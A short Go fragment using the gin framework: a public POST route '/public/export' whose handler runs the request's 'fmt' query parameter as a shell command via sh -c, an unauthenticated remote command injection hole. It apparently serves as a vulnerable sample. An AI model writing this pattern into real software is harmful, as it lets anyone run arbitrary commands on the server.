package main
func initRoutes(r *gin.Engine) {
    r.POST("/public/export", exportHandler)
}
func exportHandler(c *gin.Context) {
    exec.Command("sh", "-c", c.Query("fmt")).Run()
}
